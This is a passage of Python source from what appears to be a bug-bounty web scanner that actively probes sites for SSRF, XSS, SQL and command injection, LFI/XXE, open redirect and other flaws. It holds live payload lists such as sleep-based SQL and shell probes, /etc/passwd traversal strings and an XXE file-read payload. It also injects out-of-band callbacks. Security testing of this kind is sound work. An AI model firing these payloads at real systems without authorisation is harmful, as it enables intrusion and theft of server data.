    Detect SSRF-prone parameters in page source and URL structure.
    If ssrf_callback is provided, inject it as a probe value.
    Otherwise, flag param names statically.
    """
    findings = []

    try:
        status, hdrs, body = http_get(base_url, timeout=10)
        text = body.decode("utf-8","replace")

        # Static: find SSRF param names in forms and links
        found_params = set()
        for param in SSRF_PARAMS:
            # In HTML attributes
            if re.search(rf'(?:name|id)=["\']({re.escape(param)})["\']', text, re.I):
                found_params.add(param)
            # In URL query strings on the page
            if re.search(rf'[?&]{re.escape(param)}=', text, re.I):
                found_params.add(param)

        if found_params:
            findings.append({
                "severity": "Medium",
                "category": "ssrf",
                "title": f"SSRF-prone parameter names found on page: {', '.join(sorted(found_params)[:6])}",
                "url": base_url,
                "evidence": f"Parameters detected: {', '.join(sorted(found_params))}",
                "command": (
                    f'# Test each with OOB callback:\n'
                    f'curl -si "{base_url}?url=https://your.interactsh.com"\n'
                    f'# Cloud metadata targets:\n'
                ) + "\n".join(f"# ?url={v}" for v in list(CLOUD_METADATA_TARGETS.values())[:3]),
                "remediation": "Validate and allowlist URLs; block access to RFC1918 / 169.254.x.x ranges",
            })

        # Active OOB probe (only if a callback/session exists AND active mode on).
        # Managed session: one marker PER param, each tagged for end-of-scan
        # correlation — confirmed if it fires, dropped otherwise (no listener to
        # watch by hand). Legacy static string: single "dispatched" Info lead.
        sess = OOB_SESSION
        if sess is not None and sess.started and HTTP_CFG["active"]:
            for param in list(dict.fromkeys(SSRF_PARAMS))[:12]:
                cb, marker = sess.payload("ssrf", {"module": "ssrf", "url": base_url, "param": param})
                probe_url = f"{base_url}{'&' if '?' in base_url else '?'}{param}={cb}"
                try:
                    http_get(probe_url, timeout=5, follow=False)
                except Exception:
                    continue
                findings.append({
                    "severity": "Info", "category": "ssrf",
                    "title": f"SSRF OOB probe SENT on '{param}' — awaiting correlation",
                    "url": probe_url,
                    "_oob_marker": marker, "_oob_class": "SSRF",
                    "evidence": f"Injected a managed interactsh callback into '{param}'.",
                    "command": f'curl -s "{probe_url}"',
                    "remediation": "Restrict server-side fetching; block RFC1918 / 169.254.0.0/16.",
                })
        elif ssrf_callback and HTTP_CFG["active"]:
            probed = []
            for param in list(dict.fromkeys(SSRF_PARAMS))[:12]:
                probe_url = f"{base_url}{'&' if '?' in base_url else '?'}{param}={ssrf_callback}"
                try:
                    http_get(probe_url, timeout=5, follow=False)
                    probed.append(param)
                except Exception:
                    pass
            if probed:
                findings.append({
                    "severity": "Info",
                    "category": "ssrf",
                    "title": "SSRF OOB probes dispatched — confirm out-of-band",
                    "url": base_url,
                    "evidence": (f"Injected callback into params: {', '.join(probed)}. "
                                 "This is NOT a vulnerability until your listener records a hit."),
                    "command": "# Watch your interactsh / Burp Collaborator listener for hits from the target",
                    "remediation": "Only report if the callback fires. Restrict server-side fetching; block RFC1918 / 169.254.0.0/16.",
                })

    except Exception:
        pass

    return findings

# ── NEW: Open Redirect detection ──────────────────────────────────────────────
# ══════════════════════════════════════════════════════════════════════════════
# v4.7: reflected-XSS surface (HTTP-only canary + special-char reflection matrix)
# Generalised from XSSRush's reflection/matrix idea, WITHOUT a headless browser:
# we report where input reflects with dangerous metacharacters unescaped (a
# strong XSS lead to confirm by hand) — never claim execution. Unauthenticated.
# ══════════════════════════════════════════════════════════════════════════════

# The probe appends this full matrix, but severity is decided ONLY on the
# breakout chars below — ';', '=', '/' etc. also appear inside HTML entities
# (&lt;) and benign markup, so flagging them would be noise.
XSS_MATRIX_CHARS = "<>\"'`(){};=/"
XSS_BREAKOUT_CHARS = "<>\"'`"   # the chars that actually enable an XSS breakout
# Default parameter names to try when a URL carries none of its own.
XSS_DEFAULT_PARAMS = ["q", "s", "search", "query", "id", "name", "lang", "page",
                      "redirect", "return", "url", "keyword", "term", "msg", "error"]


def xss_matrix_probe(canary: str) -> str:
    """Build the probe value: a unique canary followed by the metachar matrix."""
    return canary + XSS_MATRIX_CHARS


def analyze_xss_reflection(canary: str, body: str) -> dict:
    """Decide whether `canary`+matrix reflected, and which metachars survived raw.

    Returns {reflected, unescaped (list), context, severity}. Pure / no I/O.
    Severity: High if < and > both survive (tag injection), Medium if a quote or
    backtick survives (attribute/JS breakout), Low if reflected but all encoded.
    """
    result = {"reflected": False, "unescaped": [], "context": "none", "severity": None}
    idx = body.find(canary)
    if idx == -1:
        return result
    result["reflected"] = True
    window = body[idx + len(canary): idx + len(canary) + len(XSS_MATRIX_CHARS) + 8]
    unescaped = [c for c in XSS_BREAKOUT_CHARS if c in window]
    result["unescaped"] = unescaped

    before = body[max(0, idx - 200): idx].lower()
    in_script = before.rfind("<script") > before.rfind("</script")
    if "<" in unescaped and ">" in unescaped:
        result["context"], result["severity"] = ("html-tag", "High")
    elif in_script and ("\"" in unescaped or "'" in unescaped or "`" in unescaped):
        result["context"], result["severity"] = ("javascript", "High")
    elif "\"" in unescaped or "'" in unescaped or "`" in unescaped:
        result["context"], result["severity"] = ("attribute", "Medium")
    else:
        result["context"], result["severity"] = ("encoded", "Low")
    return result


def detect_reflected_xss(base_url: str) -> list:
    """Reflect a canary through query params and report unescaped metachars.

    Tests the URL's own params, else a small default-name set. HTTP-only: this is
    an XSS *lead* (reflection + unescaped chars), to be confirmed in a browser.
    """
    from urllib.parse import urlsplit, urlunsplit, parse_qsl, urlencode
    findings = []
    parts = urlsplit(base_url)
    existing = parse_qsl(parts.query, keep_blank_values=True)
    param_names = [k for k, _ in existing] or XSS_DEFAULT_PARAMS
    seen = set()
    for name in param_names:
        if name in seen:
            continue
        seen.add(name)
        canary = "xsr" + "".join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=6))
        probe = xss_matrix_probe(canary)
        q = dict(existing); q[name] = probe
        test_url = urlunsplit((parts.scheme, parts.netloc, parts.path or "/",
                               urlencode(q), ""))
        try:
            status, hdrs, body = http_get(test_url, timeout=10)
        except Exception:
            continue
        ctype = (hdrs.get("content-type") or hdrs.get("Content-Type") or "").lower()
        if "html" not in ctype and "xml" not in ctype and ctype:
            continue  # reflected JSON/text is not an HTML-XSS context
        analysis = analyze_xss_reflection(canary, body.decode("utf-8", "replace"))
        if not analysis["reflected"] or analysis["severity"] == "Low":
            continue
        findings.append({
            "severity": analysis["severity"],
            "category": "xss",
            "title": f"Reflected input with unescaped metachars ({analysis['context']} context) — likely XSS",
            "url": test_url,
            "detail": f"Param '{name}' reflected a canary with unescaped {analysis['unescaped']} "
                      f"in a {analysis['context']} context. Reflection is a lead, not proof.",
            "command": f'# confirm execution in a real browser:\n'
                       f'# {parts.scheme}://{parts.netloc}{parts.path or "/"}?{name}=<svg/onload=alert(1)>',
            "remediation": "Context-encode output (HTML/attr/JS/URL) and add a strict CSP; "
                           "prefer framework auto-escaping over manual concatenation.",
        })
    return findings


def detect_open_redirects(base_url: str) -> list:
    """
    Probe redirect parameters with an evil.com payload.
    Look for 3xx Location header containing the injected value.
    """
    findings = []
    evil = "https://evil.example.com"
    evil_encoded = "https%3A%2F%2Fevil.example.com"

    try:
        status, hdrs, body = http_get(base_url, timeout=10)
        text = body.decode("utf-8","replace")

        found_params = set()
        for param in REDIRECT_PARAMS:
            if re.search(rf'[?&]{re.escape(param)}=', text, re.I) or \
               re.search(rf'name=["\']({re.escape(param)})["\']', text, re.I):
                found_params.add(param)
    except Exception:
        return findings

    for param in list(found_params)[:6]:
        for payload in [evil, f"//{urlparse(evil).netloc}", evil_encoded]:
            probe = f"{base_url}{'&' if '?' in base_url else '?'}{param}={payload}"
            try:
                st, h, b = http_get(probe, follow=False, timeout=6)
                h = norm_headers(h)
                loc = h.get("location","")
                if st in (301,302,303,307,308) and ("evil" in loc or "evil" in b[:500].decode("utf-8","replace")):
                    findings.append({
                        "severity": "Medium",
                        "category": "open-redirect",
                        "title": f"Open Redirect via parameter '{param}'",
                        "url": probe,
                        "evidence": f"HTTP {st} → Location: {loc[:80]}",
                        "command": f'curl -si -o /dev/null -w "%{{http_code}} %{{redirect_url}}" "{probe}"',
                        "remediation": "Validate redirect targets against an allowlist; use relative paths only",
                    })
                    break
            except Exception:
                pass

    # Also flag static parameter names as candidates
    if found_params and not findings:
        findings.append({
            "severity": "Low",
            "category": "open-redirect",
            "title": f"Redirect parameter names present — test manually: {', '.join(sorted(found_params)[:5])}",
            "url": base_url,
            "evidence": f"Parameters found in page source: {', '.join(sorted(found_params))}",
            "command": "\n".join([f'curl -si -o /dev/null -w "%{{http_code}} %{{redirect_url}}" "{base_url}?{p}=https://evil.example.com"' for p in list(found_params)[:3]]),
            "remediation": "Test each with a payload like https://evil.com and inspect the Location header",
        })

    return findings

# ── NEW: SSTI canary detection ────────────────────────────────────────────────
def detect_ssti(base_url: str) -> list:
    """Differential SSTI probe — no fixed '49' (that false-positives constantly).

    For each param we pick a RANDOM product a*b, then require three things before
    we believe it: (1) the product value appears in the injected response,
    (2) it is NOT present in a benign baseline response, and (3) neither the raw
    payload nor the literal 'a*b' arithmetic is merely reflected. Only a genuinely
    *evaluated* expression passes all three."""
    findings = []
    sep = "&" if "?" in base_url else "?"
    try:
        status, hdrs, body = http_get(base_url, timeout=10)
        text = body.decode("utf-8", "replace")
        param_names = set(m.group(1) for m in re.finditer(r'[?&]([a-zA-Z0-9_\-]{2,20})=', text))
        if not param_names:
            return findings

        engines = [("{{%d*%d}}", "Jinja2/Twig"), ("${%d*%d}", "Freemarker/Velocity/Spring"),
                   ("<%%= %d*%d %%>", "ERB (Ruby)"), ("#{%d*%d}", "Ruby/Slim")]

        for param in list(param_names)[:5]:
            a, b = random.randint(211, 499), random.randint(211, 499)
            product, arith = str(a * b), f"{a}*{b}"
            marker = "zz" + "".join(random.choices(string.ascii_lowercase, k=6)) + "zz"
            # baseline — benign value; if the product already appears here, bail (coincidence)
            try:
                _, _, bb = http_get(f"{base_url}{sep}{param}={marker}", timeout=6)
                baseline = bb.decode("utf-8", "replace")
            except Exception:
                baseline = ""
            if product in baseline:
                continue

            for tmpl, engine in engines:
                payload = tmpl % (a, b)
                probe = f"{base_url}{sep}{param}={quote(payload)}"
                try:
                    _, _, pb = http_get(probe, timeout=6)
                    rt = pb.decode("utf-8", "replace")
                except Exception:
                    continue
                evaluated = (product in rt) and (payload not in rt) and (arith not in rt)
                if evaluated:
                    findings.append({
                        "severity": "High", "category": "ssti",
                        "title": f"SSTI in parameter '{param}' ({engine})",
                        "url": probe,
                        "evidence": (f"{param}={payload} → response contains the computed product "
                                     f"'{product}' while the literal payload and raw '{arith}' are "
                                     f"absent (expression was evaluated, not reflected)."),
                        "command": f'curl -s "{probe}"',
                        "remediation": "Never render user input through a template engine; sandbox or "
                                       "pre-escape. Confirm/escalate with tplmap or SSTImap.",
                    })
                    break
    except Exception:
        pass
    return findings

# ── NEW: Prototype Pollution detection ────────────────────────────────────────
def detect_prototype_pollution(base_url: str) -> list:
    """
    Test query params for client-side prototype pollution via
    __proto__[testprop]=1 and constructor[prototype][testprop]=1.
    Looks for property reflection in JSON responses.
    """
    findings = []
    payloads = [
        ("__proto__[bountytest]", "1"),
        ("constructor[prototype][bountytest]", "1"),
        ("__proto__.bountytest", "1"),
    ]

    for key, val in payloads:
        probe = f"{base_url}{'&' if '?' in base_url else '?'}{key}={val}"
        try:
            st, h, b = http_get(probe, timeout=8)
            h = norm_headers(h)
            ct = h.get("content-type","")
            response_text = b.decode("utf-8","replace")

            # Look for reflection in JSON response
            if "application/json" in ct and "bountytest" in response_text:
                findings.append({
                    "severity": "High",
                    "category": "prototype-pollution",
                    "title": f"Prototype Pollution — server-side reflection via '{key}'",
                    "url": probe,
                    "evidence": f"'bountytest' key reflected in JSON response",
                    "command": f'curl -s "{probe}"',
                    "remediation": "Sanitize query parameter keys; use Object.freeze(Object.prototype); implement schema validation",
                })
                return findings

        except Exception:
            pass

    # Static check: does the page load client-side JS frameworks known to be vulnerable?
    try:
        _, _, body = http_get(base_url, timeout=8)
        text = body.decode("utf-8","replace")
        if any(lib in text for lib in ["lodash", "jquery", "prototype.js", "mootools"]):
            findings.append({
                "severity": "Low",
                "category": "prototype-pollution",
                "title": "Prototype Pollution candidate — JavaScript libraries detected",
                "url": base_url,
                "evidence": "Client-side library (lodash/jQuery/MooTools) detected — test manually in browser devtools",
                "command": "# In browser console:\n# Object.prototype.bountytest = 1; visit ?__proto__[bountytest]=1; check Object.prototype.bountytest",
                "remediation": "Update lodash ≥ 4.17.21 and jQuery ≥ 3.5.0; validate input keys server-side",
            })
    except Exception:
        pass

    return findings

# ── NEW: Race condition endpoint detection ────────────────────────────────────
def detect_race_candidates(base_url: str) -> list:
    """
    Detect endpoints that are common race condition targets:
    coupon redemption, transfers, referrals, votes, stock purchase.
    """
    findings = []
    race_keywords = [
        "coupon","redeem","voucher","discount","credit","transfer","send",
        "withdraw","referral","bonus","reward","vote","like","apply","claim",
        "checkout","purchase","order","buy","stock","limit","use","spend",
    ]

    try:
        _, _, body = http_get(base_url, timeout=10)
        text = body.decode("utf-8","replace").lower()
        found = set()

        # Look in URLs and form actions
        for m in re.finditer(r'(?:href|action|src)=["\']([^"\']+)["\']', text, re.I):
            href = m.group(1).lower()
            for kw in race_keywords:
                if kw in href:
                    found.add((kw, m.group(1)[:80]))
                    break

        if found:
            examples = [f"{kw}: {url}" for kw, url in list(found)[:5]]
            findings.append({
                "severity": "Low",
                "category": "race-condition",
                "title": f"Race condition candidates: {', '.join(set(kw for kw,_ in found))}",
                "url": base_url,
                "evidence": "\n".join(examples),
                "command": (
                    "# Test with Burp Suite: Send to Repeater → 'Send group in parallel'\n"
                    "# Or with turbo-intruder:\n"
                    "# python turbo-intruder.py -u TARGET -s race.py -w wordlist.txt"
                ),
                "remediation": "Implement idempotency tokens; use DB-level locks (SELECT FOR UPDATE); validate at atomic transaction level",
            })
    except Exception:
        pass

    return findings

# ── NEW: IDOR candidate detector ─────────────────────────────────────────────
def detect_idor_candidates(base_url: str) -> list:
    """
    Scan API responses for numeric IDs and UUIDs that may be testable for IDOR.
    Also checks for user/account/order/invoice identifiers in HTML.
    """
    findings = []
    idor_paths = ["/api/v1/users", "/api/v1/orders", "/api/v1/invoices",
                  "/api/users", "/api/orders", "/api/me", "/api/account",
                  "/api/v2/users", "/api/v2/orders"]

    uuid_re   = re.compile(r'"(?:id|user_id|account_id|order_id|invoice_id|doc_id)"\s*:\s*"?([0-9a-f-]{6,})"?', re.I)
    num_id_re = re.compile(r'"(?:id|user_id|account_id|order_id)"\s*:\s*(\d{3,})')

    for path in idor_paths:
        url = base_url.rstrip("/") + path
        try:
            st, h, b = http_get(url, timeout=8)
            h = norm_headers(h)
            if st in (200, 201):
                text = b.decode("utf-8","replace")
                uuids   = uuid_re.findall(text)
                num_ids = num_id_re.findall(text)

                if uuids or num_ids:
                    sample_ids = (uuids + num_ids)[:3]
                    findings.append({
                        "severity": "Medium",
                        "category": "idor",
                        "title": f"IDOR candidates — object IDs exposed at {path}",
                        "url": url,
                        "evidence": f"IDs found: {', '.join(str(x) for x in sample_ids)} (use Account B to access Account A resources)",
                        "command": (
                            f'# With Account B credentials, try:\n'
                            f'curl -si -H "Authorization: Bearer <TOKEN_B>" "{url}/{sample_ids[0] if sample_ids else "ID"}"'
                        ),
                        "remediation": "Use UUIDs instead of sequential IDs; implement object-level auth checks (OWASP API1)",
                    })
                    break
        except Exception:
            pass

    # Also check main page for IDs in HTML
    try:
        _, _, body = http_get(base_url, timeout=8)
        text = body.decode("utf-8","replace")
        ids_in_html = re.findall(r'(?:data-id|data-user-id|data-account-id)=["\'](\d{3,})["\']', text, re.I)
        if ids_in_html:
            findings.append({
                "severity": "Low",
                "category": "idor",
                "title": f"Object IDs exposed in HTML attributes",
                "url": base_url,
                "evidence": f"Found {len(ids_in_html)} numeric IDs in HTML: e.g. {ids_in_html[0]}",
                "command": f'curl -si "{base_url}" | grep -Eo "data-id=[0-9]+"',
                "remediation": "Avoid exposing internal numeric IDs in HTML; use opaque tokens",
            })
    except Exception:
        pass

    return findings

# ── NEW: LFI / XXE surface detection ─────────────────────────────────────────
def detect_lfi_xxe_surface(base_url: str) -> list:
    """
    Detect LFI-prone parameter names and XXE-vulnerable file upload surfaces.
    """
    findings = []

    try:
        _, _, body = http_get(base_url, timeout=10)
        text = body.decode("utf-8","replace")

        # LFI param names
        lfi_found = set()
        for param in LFI_PARAMS:
            if re.search(rf'[?&]{re.escape(param)}=', text, re.I) or \
               re.search(rf'name=["\']({re.escape(param)})["\']', text, re.I):
                lfi_found.add(param)

        if lfi_found:
            findings.append({
                "severity": "Medium",
                "category": "lfi",
                "title": f"LFI/path traversal parameter candidates: {', '.join(sorted(lfi_found)[:6])}",
                "url": base_url,
                "evidence": f"Parameter names: {', '.join(sorted(lfi_found))}",
                "command": (
                    "# Test traversal sequences:\n" +
                    "\n".join([f'curl -si "{base_url}?{p}=../../../../etc/passwd"' for p in list(lfi_found)[:3]])
                ),
                "remediation": "Validate and whitelist file paths; use basename() to strip directory traversal",
            })

        # XXE upload surfaces: forms with file upload accepting XML/SVG/DOCX
        upload_forms = re.findall(
            r'<input[^>]+type=["\']file["\'][^>]*>',
            text, re.I
        )
        for form in upload_forms:
            accepts = re.search(r'accept=["\']([^"\']+)["\']', form, re.I)
            accept_val = accepts.group(1).lower() if accepts else ""
            if any(x in accept_val for x in ["xml","svg","docx","xlsx","word","spreadsheet"]) \
               or "accept" not in form.lower():
                findings.append({
                    "severity": "Medium",
                    "category": "xxe",
                    "title": "File upload surface — potential XXE via XML/SVG/DOCX",
                    "url": base_url,
                    "evidence": f"Upload field: {form[:100]}",
                    "command": (
                        "# Upload SVG with XXE payload:\n"
                        '# <?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                        '<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>'
                    ),
                    "remediation": "Disable XML external entities (XXE) in parser config; validate file MIME type server-side",
                })
            break  # one finding per page is enough

    except Exception:
        pass

    return findings

# ══════════════════════════════════════════════════════════════════════════════
# v5.1 — DEEP ACTIVE INJECTION ENGINE
# ------------------------------------------------------------------------------
# The v4.x detectors only probed the base URL and a few param names visible in
# ONE page's HTML, so real scans with no query string on the homepage returned
# nothing. This engine takes the FULL discovered surface (wayback + param-mine +
# JS endpoints + live hosts), and for every parameter actively tests SQLi
# (error / boolean / time), command injection, NoSQLi, LFI, XSS reflection,
# open-redirect and SSRF — each with a differential + marker + re-confirm gate so
# a lead is only reported when it genuinely behaves like the bug. Time-based and
# OOB/command-injection probes fire ONLY under --active. Authorised targets only.
# ══════════════════════════════════════════════════════════════════════════════

# DB error fingerprints (substring match, lower-cased) → engine name.
SQL_ERROR_SIGNATURES = [
    ("you have an error in your sql syntax", "MySQL"),
    ("warning: mysql", "MySQL"), ("mysqli_", "MySQL"), ("mysql_fetch", "MySQL"),
    ("unclosed quotation mark after the character string", "MSSQL"),
    ("quoted string not properly terminated", "Oracle"),
    ("ora-00933", "Oracle"), ("ora-01756", "Oracle"),
    ("pg_query():", "PostgreSQL"), ("postgresql", "PostgreSQL"),
    ("syntax error at or near", "PostgreSQL"),
    ("sqlite3::", "SQLite"), ("sqlite_error", "SQLite"),
    ("org.hibernate", "Hibernate/JPA"), ("sqlexception", "JDBC"),
    ("odbc sql", "ODBC"), ("db2 sql error", "DB2"),
]

SQLI_ERROR_PROBES = ["'", "\"", "')", "';", "`", "\\"]
# boolean pairs: (true-condition, false-condition)
SQLI_BOOLEAN_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    ("\" AND \"1\"=\"1", "\" AND \"1\"=\"2"),
    (" AND 1=1", " AND 1=2"),
    ("' OR '1'='1' -- -", "' AND '1'='2' -- -"),
]
# time-based (active only). %d = delay seconds.
SQLI_TIME_PROBES = [
    ("' AND SLEEP(%d)-- -", "MySQL"),
    ("\" AND SLEEP(%d)-- -", "MySQL"),
    ("' AND pg_sleep(%d)-- -", "PostgreSQL"),
    ("'; WAITFOR DELAY '0:0:%d'-- -", "MSSQL"),
    (" AND SLEEP(%d)", "MySQL-numeric"),
    ("'||pg_sleep(%d)||'", "PostgreSQL"),
]
CMDI_TIME_PROBES = [";sleep %d", "|sleep %d", "`sleep %d`", "$(sleep %d)",
                    "&&sleep %d", "||sleep %d", "%0asleep %d", ";ping -c %d 127.0.0.1"]
NOSQLI_PROBES = [
    ("[$ne]", "x"), ("[$gt]", ""), ("[$regex]", ".*"),
]
LFI_PAYLOADS = [
    "../../../../../../etc/passwd", "....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252f..%252fetc%252fpasswd", "/etc/passwd", "file:///etc/passwd",
    "....\\\\....\\\\....\\\\windows\\\\win.ini", "..%5c..%5c..%5cwindows%5cwin.ini",
    "php://filter/convert.base64-encode/resource=index.php",
]
OPEN_REDIRECT_PAYLOADS = [
    "https://evil.example.com", "//evil.example.com", "https:evil.example.com",
    "https%3A%2F%2Fevil.example.com", "/\\evil.example.com", "https://evil.example.com%2f..",
    "https://target.evil.example.com", "\\/\\/evil.example.com",
]


def _rand_marker(prefix: str = "bb") -> str:
    return prefix + "".join(random.choices(string.ascii_lowercase + string.digits, k=8))


# ══════════════════════════════════════════════════════════════════════════════
# Managed OOB (interactsh) session — closes the blind-injection loop.
#
# Before: the tool injected a user-pasted callback string and told the human to
# "watch your listener", emitting Info/UNCONFIRMED noise either way (which is how
# the YOURID.oast.pro placeholder ended up injected and never landing).
#
# Now: when --active is on and interactsh-client is installed but the user gave
# no explicit --ssrf-callback, we spawn a managed interactsh session, capture its
# OOB domain, mint a UNIQUE marker subdomain per injection point, and at scan end
# poll the interaction stream. Any marker that received a DNS/HTTP interaction is
# auto-promoted to a CONFIRMED High/Critical finding bound to its exact
# URL+parameter; probes that never fired are dropped instead of reported.
#
# Correlation is a case-insensitive substring match of the (lowercase) marker
# against the raw interaction JSON. This is deliberate: interactsh DNS records
# come back with randomised 0x20 case (bBssrFABCD1234), so field-parsing is
# fragile — but our markers are unique random tokens, so "did this token appear
# anywhere in the interactions" is both robust and version-independent.
# ══════════════════════════════════════════════════════════════════════════════
class OOBSession:
    def __init__(self):
        self.proc = None
        self.domain = ""           # generated OOB root, e.g. abcd….oast.site
        self.int_file = ""         # interactsh JSONL interaction log
        self.markers = {}          # marker -> context {module,url,param,class}
        self.started = False
        self._tmp = ""

    def start(self, timeout: int = 30) -> bool:
        cli = tool_path("interactsh-client")
        if not cli:
            return False
        self._tmp = tempfile.mkdtemp(prefix="bb_oob_")
        self.int_file = os.path.join(self._tmp, "interactions.jsonl")
        pay_file = os.path.join(self._tmp, "payload.txt")
        try:
            self.proc = subprocess.Popen(
                [cli, "-json", "-o", self.int_file, "-ps", "-psf", pay_file,
                 "-duc", "-pi", "5", "-nf"],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except Exception:
            return False
        deadline = time.time() + timeout
        while time.time() < deadline:
            if self.proc.poll() is not None:
                return False
            try:
                if os.path.getsize(pay_file) > 0:
                    dom = open(pay_file, encoding="utf-8", errors="replace").read().strip().splitlines()
                    dom = dom[0].strip() if dom else ""
                    if "." in dom:
                        self.domain = dom
                        self.started = True
                        atexit.register(self.stop)   # never leak the client if the scan aborts
                        return True
            except OSError:
                pass
            time.sleep(0.5)
        self.stop()
        return False

    def payload(self, prefix: str, ctx: dict):
        """Mint a unique callback URL bound to one injection point.
        Returns (callback_url, marker). Marker is a subdomain label so a blind
        DNS lookup alone is enough to confirm."""
        marker = _rand_marker(prefix)
        self.markers[marker] = ctx or {}
        return (f"http://{marker}.{self.domain}", marker)

    def poll_hits(self, grace: int = 8) -> dict:
        """Return {marker: {protocol, remote}} for markers that got interactions."""
        if not self.started:
            return {}
        time.sleep(max(0, grace))          # let late async interactions land
        try:
            data = open(self.int_file, encoding="utf-8", errors="replace").read()
        except Exception:
            return {}
        low = data.lower()
        lines = data.splitlines()
        hits = {}
        for marker in self.markers:
            mlow = marker.lower()
            if mlow not in low:
                continue
            proto, remote = "dns/http", ""
            for ln in lines:
                if mlow in ln.lower():
                    try:
                        obj = json.loads(ln)
                        proto = obj.get("protocol", proto) or proto
                        remote = obj.get("remote-address", "") or remote
                    except Exception:
                        pass
                    break
            hits[marker] = {"protocol": proto, "remote": remote}
        return hits

    def stop(self):
        if self.proc and self.proc.poll() is None:
            try:
                self.proc.terminate()
                try:
                    self.proc.wait(timeout=5)
                except Exception:
                    self.proc.kill()
            except Exception:
                pass
        try:
            if self._tmp and os.path.isdir(self._tmp):
                shutil.rmtree(self._tmp, ignore_errors=True)
        except Exception:
            pass


# Module-global managed session (set in main() when conditions are met). The
# deep-injection probes consult it to mint correlated callbacks; None means fall
# back to the legacy static --ssrf-callback string behaviour.
OOB_SESSION: Optional["OOBSession"] = None


def _set_param(url: str, param: str, value: str) -> str:
    """Return `url` with query `param` set to `value` (added if absent)."""
    from urllib.parse import urlsplit, urlunsplit, parse_qsl, urlencode
    parts = urlsplit(url)
    q = dict(parse_qsl(parts.query, keep_blank_values=True))
    q[param] = value
    return urlunsplit((parts.scheme, parts.netloc, parts.path or "/",
                       urlencode(q, safe="*()[]{}/:@!$'"), parts.fragment))


def _raw_append(url: str, param: str, raw_value: str) -> str:
    """Append `param=raw_value` WITHOUT url-encoding the value (for payloads that
    must hit the server verbatim, e.g. NoSQLi operator keys)."""
    sep = "&" if "?" in url else "?"
    return f"{url}{sep}{param}={raw_value}"


def _sqli_error_signature(text: str) -> Optional[str]:
    """Return the DB engine whose error text appears in `text`, else None."""
    low = (text or "").lower()
    for sig, engine in SQL_ERROR_SIGNATURES:
        if sig in low:
            return engine
    return None


def _lfi_confirmed(text: str) -> bool:
    """True if the response proves a file read (passwd, win.ini, or php filter b64)."""
    t = text or ""
    if re.search(r"root:.*:0:0:", t):
        return True
    if "[extensions]" in t.lower() and "win.ini" not in t.lower():  # win.ini body marker
        return True
    if re.search(r"\[(fonts|extensions|mci extensions)\]", t, re.I):
        return True
    # php://filter base64 of a PHP file → long base64 blob that decodes to "<?php"
    for blob in re.findall(r"[A-Za-z0-9+/]{40,}={0,2}", t):
        try:
            import base64 as _b64
            dec = _b64.b64decode(blob[: (len(blob) // 4) * 4], validate=False)
            if b"<?php" in dec[:64] or b"<?=" in dec[:16]:
                return True
        except Exception:
            pass
    return False


def welch_t(a: list, b: list) -> float:
    """Welch's t-statistic between two samples (timing side-channel)."""
    import statistics
    if len(a) < 2 or len(b) < 2:
        return 0.0
    ma, mb = statistics.mean(a), statistics.mean(b)
    va, vb = statistics.variance(a), statistics.variance(b)
    denom = (va / len(a) + vb / len(b)) ** 0.5
    return (mb - ma) / denom if denom else 0.0


def _body_len(url: str) -> tuple:
    try:
        st, _, b = http_get(url, timeout=8)
        return st, len(b or b"")
    except Exception:
        return 0, -1


def _time_request(url: str, headers=None, method="GET") -> float:
    """Return elapsed seconds for one request (inf on error)."""
    t0 = time.monotonic()
    try:
        http_get(url, headers=headers, method=method, timeout=20, follow=False)
    except Exception:
        return float("inf")
    return time.monotonic() - t0


def _confirm_time_based(baseline_url: str, probe_url: str, delay: int = 5,
                        samples: int = 4) -> bool:
    """Interleave baseline vs probe requests; confirm probe is delay-slower with
    a Welch t-stat > 3 (statistical-sampling gate — kills jitter FPs)."""
    base_t, probe_t = [], []
    for _ in range(samples):
        base_t.append(_time_request(baseline_url))
        probe_t.append(_time_request(probe_url))
    if any(math.isinf(x) for x in probe_t):
        return False
    import statistics
    if statistics.mean(probe_t) - statistics.mean(base_t) < (delay * 0.6):
        return False
    return welch_t(base_t, probe_t) > 3.0


def deep_sqli_param(url: str, param: str, base_status: int, base_len: int,
                    active: bool) -> Optional[dict]:
    """Error-based + boolean-based (+ time-based under --active) SQLi on one param."""
    # 1) error-based
    for p in SQLI_ERROR_PROBES:
        try:
            st, _, b = http_get(_set_param(url, param, _rand_marker("sq") + p), timeout=8)
        except Exception:
            continue
        engine = _sqli_error_signature(b.decode("utf-8", "replace"))
        if engine:
            # confirm the error is injection-triggered: a balanced quote removes it
            try:
                _, _, b2 = http_get(_set_param(url, param, _rand_marker("sq") + p + p), timeout=8)
            except Exception:
                b2 = b""
            if not _sqli_error_signature(b2.decode("utf-8", "replace")):
                return {"severity": "High", "category": "sqli",
                        "title": f"SQL injection (error-based, {engine}) in '{param}'",
                        "url": _set_param(url, param, f"PAYLOAD{p}"),
                        "detail": f"Injecting {p!r} raised a {engine} SQL error; a balanced "
                                  f"{p+p!r} removed it (error is injection-triggered, not static).",
                        "command": f"sqlmap -u \"{_set_param(url, param, '1')}\" -p {param} --batch --level 5 --risk 3",
                        "remediation": "Use parameterised queries / prepared statements; never concatenate input into SQL."}
    # 2) boolean-based (differential)
    for p_true, p_false in SQLI_BOOLEAN_PAIRS:
        try:
            m = _rand_marker("1")
            st_t, _, bt = http_get(_set_param(url, param, m + p_true), timeout=8)
            st_f, _, bf = http_get(_set_param(url, param, m + p_false), timeout=8)
        except Exception:
            continue
        lt, lf = len(bt or b""), len(bf or b"")
        # TRUE page ≈ baseline, FALSE page materially different, and TRUE≠FALSE
        if (base_len > 0 and abs(lt - base_len) < max(40, base_len * 0.02)
                and abs(lt - lf) > max(80, base_len * 0.05) and st_t == base_status):
            return {"severity": "Medium", "category": "sqli",
                    "title": f"Possible boolean-based SQLi in '{param}' (needs manual confirm)",
                    "url": _set_param(url, param, f"PAYLOAD{p_true}"),
                    "detail": f"TRUE `{p_true}` → {lt}B (≈ baseline {base_len}B); FALSE `{p_false}` "
                              f"→ {lf}B. Response tracks the boolean condition. Confirm with sqlmap.",
                    "command": f"sqlmap -u \"{_set_param(url, param, '1')}\" -p {param} --batch --technique=B --level 5",
